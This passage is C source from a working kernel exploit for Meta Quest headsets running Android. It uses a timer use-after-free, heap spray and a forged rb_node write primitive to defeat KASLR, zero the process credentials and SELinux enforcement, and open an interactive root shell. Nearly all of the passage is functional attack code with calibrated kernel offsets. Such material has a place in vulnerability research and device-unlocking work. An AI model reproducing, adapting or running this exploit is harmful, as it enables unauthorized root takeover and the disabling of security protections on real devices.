        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid)
            return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static int read_comm(pid_t pid, char *buf, size_t n)
{
    char path[64];
    int fd;
    ssize_t r;

    snprintf(path, sizeof(path), "/proc/%d/comm", (int)pid);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    r = read(fd, buf, n - 1);
    close(fd);
    if (r < 0)
        return -1;
    buf[r] = 0;
    buf[strcspn(buf, "\n")] = 0;
    return 0;
}

static void prefill_timers(int n)
{
    struct sigevent ev;
    static timer_t *pool;

    pool = calloc((size_t)n, sizeof(*pool));
    if (!pool)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &pool[i]))
            break;
}

struct plant_res {
    unsigned long long V, A, slab_pfn;
    int ok;
};

/*
 * Fork a victim.  The exec thread arms one per-thread CPU timer, then execs.
 * A sibling faults on the shared mm; the robust-list walk keeps the exec
 * thread between de_thread() and exec_mmap() long enough for core_state to
 * be set, so exec_mmap() returns -EINTR and the timer is freed while still
 * queued.  The 8 KB slab is then reclaimed by an 8192-byte socket buffer
 * whose bytes at the stale node offset form a forged rb_node.
 */
static void run_plant(unsigned long long target, int tag,
                      struct plant_res *res, unsigned char *raw, struct ev *evs)
{
    int ready_p[2], ack_p[2], tid_p[2];
    pid_t T;
    char ch;
    int etid = 0;

    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p)) {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    T = fork();
    if (T < 0) {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T == 0) {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);

    if (read(ready_p[0], &ch, 1) != 1) {
        logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] exec tid not received\n");

    siginfo_t si;

    if (wait_zombie(T, &si)) {
        logf("[-] plant%d no zombie; killing and reaping\n", tag);
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }

    char comm[64] = "?";
    read_comm(T, comm, sizeof(comm));

    long n = read_cpu(g_cpu, raw, 48u << 20);
    int c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
    unsigned long long V = 0;
    int nrec = 0;

    for (int i = 0; i < c; i++) {
        if (evs[i].type != g_ev_kmem_alloc)
            continue;
        if (evs[i].pid != etid)
            continue;
        if (evs[i].req != TIMER_ALLOC || evs[i].alloc != TIMER_ALLOC)
            continue;
        if (g_timer_low21 && (evs[i].site & 0x1fffff) != g_timer_low21)
            continue;
        if (nrec == VICTIM_IDX)
            V = evs[i].ptr;
        nrec++;
    }
    logf("[+] plant%d pid=%d etid=%d comm=%s status=%d recs=%d\n",
         tag, T, etid, comm, si.si_status, nrec);

    if (strcmp(comm, "yexec") != 0) {
        /* Exec completed; the timer cleanup path was the normal one. */
        trace_stop();
        logf("[-] plant%d exec succeeded on this attempt; reaping\n", tag);
        waitpid(T, NULL, 0);
        return;
    }
    if (!V || nrec <= VICTIM_IDX) {
        trace_stop();
        logf("[-] plant%d victim timer not captured; holding zombie\n", tag);
        g_held++;
        return;
    }

    unsigned long long pfn = (V - g_base) >> 12;
    unsigned long long slab_pfn = pfn & ~1ULL;
    int free_seen = 0;

    for (int i = 0; i < c; i++)
        if (evs[i].type == g_ev_page_free && evs[i].order == 1 &&
            evs[i].pfn == slab_pfn)
            free_seen = 1;
    logf("[+] plant%d V=%#llx node=%#llx pfn=%#llx slab=%#llx free_seen=%d\n",
         tag, V, V + NODE_OFF, pfn, slab_pfn, free_seen);

    ensure_pool();
    ensure_raw();
    atomic_store(&g_burst, 0);
    atomic_store(&g_stop_spray, 0);

    long t0 = now_ms();
    while (!free_seen && now_ms() - t0 < 15000) {
        for (int cpu = 0; cpu < 8 && !free_seen; cpu++) {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
            int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

            for (int j = 0; j < k; j++)
                if (evs[j].type == g_ev_page_free && evs[j].order == 1 &&
                    evs[j].pfn == slab_pfn)
                    free_seen = 1;
        }
        if (!free_seen)
            usleep(1000);
    }
    logf("[+] plant%d free_seen=%d after %ldms\n", tag, free_seen, now_ms() - t0);
    if (!free_seen) {
        trace_stop();
        logf("[-] plant%d victim slab not freed; holding zombie\n", tag);
        g_held++;
        return;
    }

    size_t off = (size_t)((V & 0x1fff) + NODE_OFF);
    unsigned char *payload = malloc(SOCKBUF);

    if (!payload)
        park_forever("payload alloc failed");
    if (g_pc_delta_mode) {
        /*
         * The victim slab is an order-1 (8 KB) allocation, so it is 8 KB
         * aligned.  V is the timer object inside it, hence V & ~0x1fff is
         * the true slab base.  (Page-aligning V+NODE_OFF would instead
         * pick the second page whenever the object lives there, pushing
         * the rb_erase parent+8/parent+16 side effects out of our buffer.)
         */
        unsigned long long base = V & ~0x1fffULL;

        g_plant_pc = base + g_pc_delta;
    }
    build_zero(payload, off, target);
    logf("[build] tag=%d pc=%#llx off=%#zx target=%#llx "
         "n0=%#llx n8=%#llx n16=%#llx\n",
         tag, g_plant_pc, off, target,
         *(unsigned long long *)(payload + off),
         *(unsigned long long *)(payload + off + 8),
         *(unsigned long long *)(payload + off + 0x10));

    atomic_store(&g_burst, 1);
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    int per = g_pool_n / SPRAY_THREADS;

    for (int i = 0; i < SPRAY_THREADS; i++) {
        args[i].payload = payload;
        args[i].sock_first = i * per;
        args[i].sock_count = per;
        args[i].cpu = 3 + (i % 3);
        pthread_create(&th[i], NULL, spray_thread, &args[i]);
    }

    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 3000) {
        for (int cpu = 0; cpu < 8 && !hit; cpu++) {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
            int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

            for (int j = 0; j < k; j++)
                if (evs[j].type == g_ev_page_alloc && evs[j].order == 1 &&
                    evs[j].pfn == slab_pfn && (evs[j].gfp & 0x400000))
                    hit = 1;
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++) {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
        int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

        for (int j = 0; j < k; j++)
            if (evs[j].type == g_ev_page_alloc && evs[j].order == 1 &&
                evs[j].pfn == slab_pfn && (evs[j].gfp & 0x400000))
                hit = 1;
    }
    logf("[+] plant%d burst hit=%d after %ldms\n", tag, hit, now_ms() - t1);
    if (!hit) {
        logf("[-] plant%d burst missed; holding zombie\n", tag);
        g_held++;
        return;
    }

    /* Let the winning write finish copying into the reclaimed page. */
    usleep(5000);
    int st = 0;

    if (waitpid(T, &st, 0) == T)
        logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->V = V;
    res->A = V + NODE_OFF;
    res->slab_pfn = slab_pfn;
    res->ok = 1;
    free(payload);
}

/*
 * ------------------------------------------------------------------
 * KASLR slide and SELinux permissive
 * ------------------------------------------------------------------
 */

/*
 * The calibration pass creates POSIX timers, so the kmem trace contains the
 * absolute runtime address of do_timer_create+0x94.  KASLR only shifts the
 * image by a multiple of 2 MB, so the low 21 bits are invariant and the
 * difference from the link-time address is the exact slide for this boot.
 */
static unsigned long long derive_slide(void)
{
    unsigned long long s;

    if (!g_build_verified)
        return 0;
    if (!g_timer_site || g_timer_site < LINK_TIMER_SITE)
        return 0;
    s = g_timer_site - LINK_TIMER_SITE;
    if (s & (KASLR_ALIGN - 1))
        return 0;
    if (s < KASLR_MIN || s > KASLR_MAX)
        return 0;
    return s;
}

static int read_enforce(void)
{
    char b[16];
    ssize_t n;
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    int v = -1;

    if (fd < 0)
        return -1;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    b[n] = 0;
    if (sscanf(b, "%d", &v) != 1)
        return -1;
    return v;
}

static int read_int_file(const char *path)
{
    char b[32];
    ssize_t n;
    int fd = open(path, O_RDONLY);
    int v = -1;

    if (fd < 0)
        return -1;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    b[n] = 0;
    if (sscanf(b, "%d", &v) != 1)
        return -1;
    return v;
}

/*
 * struct selinux_state begins with:
 *   bool enforcing;      // offset 0 (CONFIG_SECURITY_SELINUX_DEVELOP=y)
 *   bool checkreqprot;   // offset 1
 *   bool initialized;    // offset 2
 *   bool policycap[..];  // offset 3
 * The verified primitive is a single 8-byte NULL store at `target` itself
 * (measured: a base-target write to sysctl_perf_event_paranoid changed
 * /proc/sys/kernel/perf_event_paranoid, not the +8 neighbour).  So target =
 * selinux_state clears enforcing and the adjacent bools.  Bytes 0..15 are
 * only bools/padding; status_page is at +16, so the pointer fields are not
 * touched.  getenforce reads state->enforcing directly.
 */
static int zero_selinux(unsigned char *raw, struct ev *evs)
{
    unsigned long long sel, target;

    if (!g_slide) {
        logf("[-] no verified KASLR slide; refusing selinux write\n");
        return -1;
    }
    sel = LINK_SELINUX_STATE + g_slide;

    /*
     * The forged node has rb_left = target, rb_right = NULL and
     * __rb_parent_color = 0; rb_erase()'s left-only branch stores the
     * (zero) parent colour at rb_left, i.e. an 8-byte NULL at `target`.
     * target = selinux_state therefore zeroes enforcing exactly.
     */
    target = sel;
    logf("[+] runtime selinux_state=%#llx target=%#llx\n", sel, target);

    /*
     * A "burst hit" only proves the 8K slab was reclaimed by an order-1
     * compound allocation; it does not prove the payload bytes won.  Keep
     * planting and check the observable effect.  A miss holds a zombie,
     * which is safe only while this process stays alive, so the caller
     * parks at the end whenever g_held is nonzero.
     */
    for (int attempt = 0; attempt < 8; attempt++) {
        struct plant_res r;

        memset(&r, 0, sizeof(r));
        logf("[+] selinux plant attempt %d/8\n", attempt + 1);
        run_plant(target, 1, &r, raw, evs);
        int e = read_enforce();

        logf("[+] after plant: hit=%d held=%u enforce=%d\n",
             r.ok, g_held, e);
        if (e == 0)
            return 0;
    }
    logf("[-] selinux zero-write did not change enforcing\n");
    return -1;
}

/*
 * The NULL store above also clears `initialized` (offset 2).  With
 * initialized == 0 the kernel treats SELinux as not-yet-loaded:
 * security_compute_av() allows everything, but context queries such as
 * /proc/self/attr/current return -EINVAL.  That is "disabled", not
 * "permissive", and some Android services dislike it.
 *
 * The same rb_erase() primitive can write 0x01 instead of 0x00: set the
 * forged node's __rb_parent_color to 1.  __rb_parent(1) == NULL, so the
 * parent branch is never taken (same safe path), and the store writes
 * 1 to rb_left.  Pointing that at selinux_state + 2 sets
 * state->initialized = true while leaving state->enforcing == 0, so the
 * policy stays loaded and permissive, and no SID table is rebuilt.
 */
static int selinux_initialized_probe(void)
{
    char b[256];
    int fd = open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC);
    ssize_t n;

    if (fd < 0)
        return 0;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    return n > 0;
}

static int restore_initialized(unsigned char *raw, struct ev *evs)
{
    unsigned long long sel, target;
    unsigned long long saved_pc = g_plant_pc;

    if (!g_slide)
        return -1;
    if (selinux_initialized_probe()) {
        logf("[+] selinux already reports initialized\n");
        return 0;
    }

    sel = LINK_SELINUX_STATE + g_slide;
    target = sel + 2; /* state->initialized */
    g_plant_pc = 1;
    logf("[+] restoring selinux_state.initialized at %#llx\n", target);

    for (int attempt = 0; attempt < 8; attempt++) {
        struct plant_res r;

        memset(&r, 0, sizeof(r));
        logf("[+] init plant attempt %d/8\n", attempt + 1);
        run_plant(target, 1, &r, raw, evs);
        if (selinux_initialized_probe()) {
            g_plant_pc = saved_pc;
            logf("[+] SELINUX_INITIALIZED_RESTORED\n");
            return 0;
        }
        logf("[+] after init plant: hit=%d held=%u initialized=0\n",
             r.ok, g_held);
    }

    g_plant_pc = saved_pc;
    logf("[-] could not restore selinux initialized\n");
    return -1;
}



/* ------------------------------------------------------------------ */
/* cred leak                                                           */
/* ------------------------------------------------------------------ */

/*
 * The child execs this binary to escape the worker's address space, then
 * blocks.  Exec's own prepare_exec_creds() allocation is ambiguous: the
 * kernel may make short-lived copies around an exec (SELinux, binfmt, ...),
 * and picking the wrong one leaves the real cred untouched.
 *
 * Instead we trace a separate, deliberately *cred-changing* syscall.  A
 * plain sys_setuid() on 5.10 always does prepare_creds() before checking
 * permission, and on success commit_creds() makes that exact object
 * current->cred.  With getuid() == geteuid() == 2000 the syscall is
 * permitted (kuid == old->uid) and allocates exactly one cred_jar object.
 * The child blocks after it, so the leaked address is the live cred.
 */
static unsigned long long leak_cred(unsigned char *raw, struct ev *evs,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode, const char *cmd)
{
    for (int attempt = 0; attempt < 4; attempt++) {
        int go[2], st[2];
        pid_t p;
        int hval = 0, got_h = 0, got_h2 = 0;

        if (pipe(go) || pipe(st))
            return 0;
        p = fork();
        if (p == 0) {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                char *const av_run[] = { (char *)"/proc/self/exe", (char *)"wait",
                                         (char *)"run", (char *)cmd, NULL };
                char *const av_shell[] = { (char *)"/proc/self/exe", (char *)"wait",
                                           (char *)"shell", NULL };
                char *const av_verify[] = { (char *)"/proc/self/exe", (char *)"wait",
                                            (char *)"verify", NULL };
                char *const ep[] = { (char *)"PATH=/system/bin:/system/xbin", NULL };

                execve("/proc/self/exe",
                       cmd ? av_run : (shell_mode ? av_shell : av_verify), ep);
            }
            _exit(127);
        }
        if (p < 0) {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);

        /* Phase 1: let the exec finish with tracing off. */
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        {
            struct pollfd pf = { .fd = st[0], .events = POLLIN };

            if (poll(&pf, 1, 3000) > 0 &&
                read(st[0], &hval, sizeof(hval)) == sizeof(hval) &&
                hval == CHILD_HELLO)
                got_h = 1;
        }
        if (!got_h) {
            logf("[cred] attempt=%d child=%d no hello (%s)\n",
                 attempt, p, strerror(errno));
            close(go[1]);
            close(st[0]);
            kill(p, SIGKILL);
            waitpid(p, NULL, 0);
            continue;
        }

        /*
         * Phase 2: trace exactly one setuid(getuid()) in the blocked child.
         * Its prepare_creds() is the only cred_jar allocation on this path,
         * and commit_creds() installs it, so it is guaranteed live.
         */
        trace_start();
        if (write(go[1], "B", 1) != 1)
            logf("[!] leak phase2 write failed\n");
        hval = 0;
        {
            struct pollfd pf = { .fd = st[0], .events = POLLIN };

            if (poll(&pf, 1, 3000) > 0 &&
                read(st[0], &hval, sizeof(hval)) == sizeof(hval) &&
                hval == CHILD_HELLO)
                got_h2 = 1;
        }
        trace_stop();
        if (!got_h2) {
            logf("[cred] attempt=%d child=%d no phase2 hello (%s)\n",
                 attempt, p, strerror(errno));
            close(go[1]);
            close(st[0]);
            kill(p, SIGKILL);
            waitpid(p, NULL, 0);
            continue;
        }

        long n = read_cpu(g_cpu, raw, 48u << 20);
        int c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
        unsigned long long R = 0, site = 0;
        int nr = 0;

        for (int i = 0; i < c; i++) {
            if (evs[i].type != g_ev_kmem_alloc)
                continue;
            if (evs[i].pid != (int)p)
                continue;
            if (evs[i].req != CRED_REQ || evs[i].alloc != CRED_ALLOC)
                continue;
            if (g_cred_low21 && (evs[i].site & 0x1fffff) != g_cred_low21)
                continue;
            /*
             * sys_setuid() allocates exactly one cred and commits it.  Take
             * the first (and normally only) match; later same-size
             * allocations on this path would be unrelated.
             */
            if (!R) {
                R = evs[i].ptr;
                site = evs[i].site;
            }
            nr++;
        }
        if (R) {
            g_cred_low21 = (unsigned)(site & 0x1fffff);
            logf("[+] cred=%#llx site_low21=%#x matches=%d\n",
                 R, g_cred_low21, nr);
            *out_pid = p;
            *out_go = go[1];
            *out_st = st[0];
            return R;
        }
        logf("[-] attempt=%d child=%d no cred alloc recs=%d\n",
             attempt, p, c);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* child / worker                                                      */
/* ------------------------------------------------------------------ */

static int wait_child_main(int shell_mode, const char *cmd)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    logf("[child] enter pid=%d ppid=%d\n", getpid(), getppid());
    (void)signal(SIGPIPE, SIG_IGN);
    pin(g_cpu);

    /*
     * The exec got us into a clean address space.  Report phase 1, then let
     * the parent trace a single setuid(getuid()): sys_setuid() always calls
     * prepare_creds() on 5.10 and commit_creds() installs it, so the object
     * the parent leaks is unambiguously current->cred.  Report phase 2 and
     * block until the rb_erase write has been planted.
     */
    logf("[child] ready pid=%d\n", getpid());
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
        _exit(131);
    {
        uid_t u = (uid_t)syscall(SYS_getuid);

        logf("[child] setuid(getuid()) uid=%d\n", (int)u);
        errno = 0;
        if (syscall(SYS_setuid, u) != 0) {
            logf("[-] setuid(getuid()) failed errno=%d\n", errno);
            _exit(134);
        }
    }
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(132);
    if (read(3, &ch, 1) != 1)
        _exit(133);
    close(3);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    logf("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);

    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0 || rep.reuid != 0) {
        logf("[-] escalation failed; cred write did not land\n");
        _exit(3);
    }

    /*
     * Dump the live credential sets before exec.  /proc/self/status reads the
     * task's current cred, so CapInh/CapPrm/CapEff/CapAmb here show exactly
     * what the kernel will feed into cap_bprm_creds_from_file().
     */
    {
        char b[8192];
        int f = open("/proc/self/status", O_RDONLY);

        if (f >= 0) {
            ssize_t n = read(f, b, sizeof(b) - 1);

            close(f);
            if (n > 0) {
                char *p = b;

                b[n] = 0;
                while (p && *p) {
                    char *nl = strchr(p, '\n');

                    if (nl)
                        *nl = 0;
                    if (!strncmp(p, "Cap", 3) || !strncmp(p, "NoNewPrivs", 10) ||
                        !strncmp(p, "Seccomp", 7))
                        logf("[pre-exec] %s\n", p);
                    p = nl ? nl + 1 : NULL;
                }
            }
        }
        f = open("/proc/self/attr/current", O_RDONLY);
        if (f >= 0) {
            ssize_t n = read(f, b, sizeof(b) - 1);

            close(f);
            if (n > 0) {
                b[n] = 0;
                b[strcspn(b, "\n")] = 0;
                logf("[pre-exec] context=%s\n", b);
            }
        }
    }

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin",
            (char *)"HOME=/data/local/tmp",
            (char *)"TERM=xterm-256color",
            (char *)"PS1=root@quest:\\w # ",
            NULL
        };

        if (cmd) {
            char *const av[] = { (char *)"sh", (char *)"-c", (char *)cmd, NULL };

            logf("[child] running command as root: %s\n", cmd);
            execve("/system/bin/sh", av, envp);
        } else if (shell_mode) {
            char *const av[] = { (char *)"sh", (char *)"-i", NULL };

            logf("[child] dropping to interactive root shell (uid 0)\n");
            execve("/system/bin/sh", av, envp);
        } else {
            char *const av[] = { (char *)"sh", (char *)"-c",
                (char *)"id; cat /proc/self/attr/current; "
                        "echo ROOT_SHELL_OK", NULL };

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

/* Read a blocked child's live cred via /proc/<pid>/status (capability lines). */
static void dump_child_caps(const char *tag, pid_t pid)
{
    char path[64], b[8192];
    int f;

    snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
    f = open(path, O_RDONLY);
    if (f < 0) {
        logf("[%s] open %s failed\n", tag, path);
        return;
    }
    ssize_t n = read(f, b, sizeof(b) - 1);

    close(f);
    if (n <= 0)
        return;
    b[n] = 0;
    {
        char *p = b;

        while (p && *p) {
            char *nl = strchr(p, '\n');

            if (nl)
                *nl = 0;
            if (!strncmp(p, "Cap", 3))
                logf("[%s] %s\n", tag, p);
            p = nl ? nl + 1 : NULL;
        }
    }
}

/*
 * Refuse to run a Quest 3 payload on a Quest 3S, and vice versa.  The two
 * devices share a kernel family but not symbol addresses; running the wrong
 * binary would only reach a failed calibration at best.
 *
 * Both accepted kernel releases are calibrated profiles: the original build
 * and the 5f77 OTA image were each extracted from the device's own vmlinux and
 * have identical do_timer_create/selinux_state/sysctl_perf_event_paranoid
 * addresses. A different kernel release is still refused before tracefs.
 */
extern int __system_property_get(const char *name, char *value);

static int target_gate(void)
{
    char dev[128] = {0};
    char build[128] = {0};
    struct utsname uts;
    int n;

    if (__system_property_get("ro.product.device", dev) <= 0 || !dev[0]) {
        logf("[-] TARGET_MISMATCH: cannot read ro.product.device; "
             "refusing to run\n");
        return -1;
    }
    if (strcmp(dev, TARGET_NAME)) {
        logf("[-] TARGET_MISMATCH: device=%s payload=%s (%s); "
             "use the %s payload\n",
             dev, TARGET_NAME, TARGET_LABEL,
             strcmp(dev, "eureka") ? (strcmp(dev, "panther") ? "matching" :
                                      "Lantern-3s (Quest 3S)") :
                                     "Lantern-3 (Quest 3)");
        return -1;
    }

    if (uname(&uts) != 0 || !uts.release[0]) {
        logf("[-] KERNEL_MISMATCH: cannot read the kernel release "
             "(expected %s or %s); refusing to run\n",
             TARGET_KERNEL, TARGET_KERNEL_ALT);
        return -2;
    }
    if (strcmp(uts.release, TARGET_KERNEL) &&
        strcmp(uts.release, TARGET_KERNEL_ALT)) {
        logf("[-] KERNEL_MISMATCH: device=%s kernel=%s expected=%s or %s; "
             "refusing to run an exploit calibrated for another kernel\n",
             dev, uts.release, TARGET_KERNEL, TARGET_KERNEL_ALT);
        return -2;
    }
    /*
     * The OS incremental is only logged: several system builds ship the same
     * kernel image. The 5f77 OTA build was symbol-verified from its own
     * vmlinux and kept the three image addresses used by the 6deb build.
     */
    n = __system_property_get("ro.build.version.incremental", build);
    if (n <= 0 || !build[0]) {
        logf("[!] os build unreadable; kernel %s matches, continuing\n",
             uts.release);
    } else if (strcmp(build, TARGET_BUILD) &&
               strcmp(build, TARGET_BUILD_ALT)) {
        logf("[i] os build=%s differs from the reference %s/%s; "
             "kernel=%s matches, continuing\n", build, TARGET_BUILD,
             TARGET_BUILD_ALT, uts.release);
    }
    g_build_verified = 1;
    logf("[+] target=%s (%s) kernel=%s verified=1%s os_build=%s\n",
         TARGET_NAME, TARGET_LABEL, uts.release,
         strcmp(uts.release, TARGET_KERNEL) ? " (5f77 OTA profile)" : "",
         build);
    return 0;
}

static int worker_main(int argc, char **argv)
{
    unsigned char *raw;
    struct ev *evs;
    int shell_mode = 0, leak_only = 0, ids_mode = 0, se_mode = 0, diag_mode = 0;
    int cred_only = 0, cap_mode = 0;
    /*
     * This kernel's struct cred layout differs from a naive source-order
     * assumption.  Verified from the syscall disassembly:
     *   usage @0 (4 bytes), uid @4, gid @8, suid @12, euid @20, egid @24,
     *   fsuid @28, fsgid @32.
     * The rb_erase primitive stores 8 zero bytes at the target, so
     * target = cred+4 clears uid and gid in one shot without touching
     * usage (which would break refcounting).
     */
    unsigned long long cred_delta = 4;
    const char *root_cmd = NULL;
    int argi = 1;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > argi && !strcmp(argv[argi], "wait")) {
        int sm = 0;
        const char *cmd = NULL;
        int gate;

        /* The wait child is normally spawned by an already-gated parent, but
         * a direct invocation must not skip the device/build check. */
        gate = target_gate();
        if (gate != 0)
            return gate == -2 ? 5 : 4;

        if (argc > argi + 1) {
            if (!strcmp(argv[argi + 1], "shell") || !strcmp(argv[argi + 1], "sh"))
                sm = 1;
            else if (!strcmp(argv[argi + 1], "run") && argc > argi + 2)
                cmd = argv[argi + 2];
        }
        return wait_child_main(sm, cmd);
    }
    if (argc > argi && (!strcmp(argv[argi], "shell") || !strcmp(argv[argi], "sh"))) {
        shell_mode = 1;
        argi++;
    } else if (argc > argi && !strcmp(argv[argi], "run")) {
        if (argc > argi + 1)
            root_cmd = argv[argi + 1];
        argi += 2;
    } else if (argc > argi && !strcmp(argv[argi], "leak")) {
        leak_only = 1;
        argi++;
    } else if (argc > argi && !strcmp(argv[argi], "ids")) {
        ids_mode = 1;
        argi++;
    } else if (argc > argi && (!strcmp(argv[argi], "se") ||
                               !strcmp(argv[argi], "selinux") ||
                               !strcmp(argv[argi], "permissive"))) {
        se_mode = 1;
        argi++;
    } else if (argc > argi && !strcmp(argv[argi], "diag")) {
        diag_mode = 1;
        argi++;
    } else if (argc > argi && !strcmp(argv[argi], "caps")) {
        /*
         * uid 0 plus CAP_SYS_ADMIN: clear cred->securebits (drops
         * SECURE_NOROOT) and set cred->cap_inheritable to a kernel pointer
         * whose low bits grant the capabilities the Magisk payload needs.
         * The pointer's bit 21 supplies CAP_SYS_ADMIN; see the cap block in
         * the main flow.
         */
        cred_only = 1;
        cap_mode = 1;
        cred_delta = 4;
        argi++;
    } else if (argc > argi && !strcmp(argv[argi], "cred")) {
        cred_only = 1;
        argi++;
    } else if (argc > argi && !strcmp(argv[argi], "cred8")) {
        cred_only = 1;
        cred_delta = 8;
        argi++;
    } else if (argc > argi && !strcmp(argv[argi], "cred4")) {
        cred_only = 1;
        cred_delta = 4;
        argi++;
    } else if (argc > argi && !strcmp(argv[argi], "verify")) {
        argi++;
    } else {
        /* Default: drop into an interactive root shell once uid 0 is reached. */
        shell_mode = 1;
    }

    {
        int gate = target_gate();

        if (gate != 0)
            return gate == -2 ? 5 : 4;
    }

    /* Optional flag: use the rb_right branch so low capability bits survive. */
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "rchild"))
            g_rchild_opt = 1;
    }
    if (g_rchild_opt) {
        logf("[-] refusing rchild: the rb_right store panics in "
             "rb_erase/rb_leftmost on this kernel (verified twice); "
             "staying on the proven left-only path\n");
        return 1;
    }

    /* cred/cred4/cred8 may be combined with `run <cmd>` to skip SELinux. */
    if (cred_only && argc > argi && !strcmp(argv[argi], "run")) {
        if (argc > argi + 1)
            root_cmd = argv[argi + 1];
        argi += 2;
    }
    if (cap_mode && !root_cmd)
        root_cmd = "id; grep -E 'Cap(Inh|Prm|Eff|Bnd|Amb)' /proc/self/status";

    raw = malloc(48u << 20);
    evs = malloc(sizeof(*evs) * 400000);
    if (!raw || !evs)
        return 1;

    pin(g_cpu);
    wr(TR "/buffer_size_kb", "8192");

    if (discover_event_ids() != 0) {
        logf("[-] trace event id probe failed\n");
        return 1;
    }
    enable_exploit_events();
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    kick_rss();
    usleep(50000);

    g_base = calibrate_base(raw, evs);
    if (!g_base) {
        logf("[-] base calibration failed\n");
        return 1;
    }
    logf("[+] base=%#llx\n", g_base);

    g_slide = derive_slide();
    if (g_slide)
        logf("[+] kaslr slide=%#llx timer_site=%#llx selinux_state=%#llx\n",
             g_slide, g_timer_site, LINK_SELINUX_STATE + g_slide);
    else
        logf("[!] could not derive KASLR slide (timer_site=%#llx); "
             "selinux write disabled\n", g_timer_site);

    if (diag_mode) {
        /*
         * Readable, writable image .data ints used to prove the derived
         * slide for image data and to disambiguate the exact store offset.
         * The 16-byte window at LINK_PERF_PARANOID holds only plain ints,
         * so a NULL store in either half is harmless:
         *   +0  sysctl_perf_event_paranoid      (readable /proc value)
         *   +8  sysctl_perf_event_sample_rate
         *   +12 sysctl_perf_cpu_time_max_percent (readable /proc value)
         * Passing the base (not base-8) makes the target+0 and target+8
         * models both observable: paranoid changes in one, cpu_max in the
         * other.
         */
        const char *pp = "/proc/sys/kernel/perf_event_paranoid";
        const char *pc = "/proc/sys/kernel/perf_cpu_time_max_percent";
        int p0 = read_int_file(pp), c0 = read_int_file(pc);
        unsigned long long target;

        if (!g_slide) {
            logf("[-] no verified KASLR slide; refusing diag write\n");
            return 1;
        }
        target = LINK_PERF_PARANOID + g_slide;
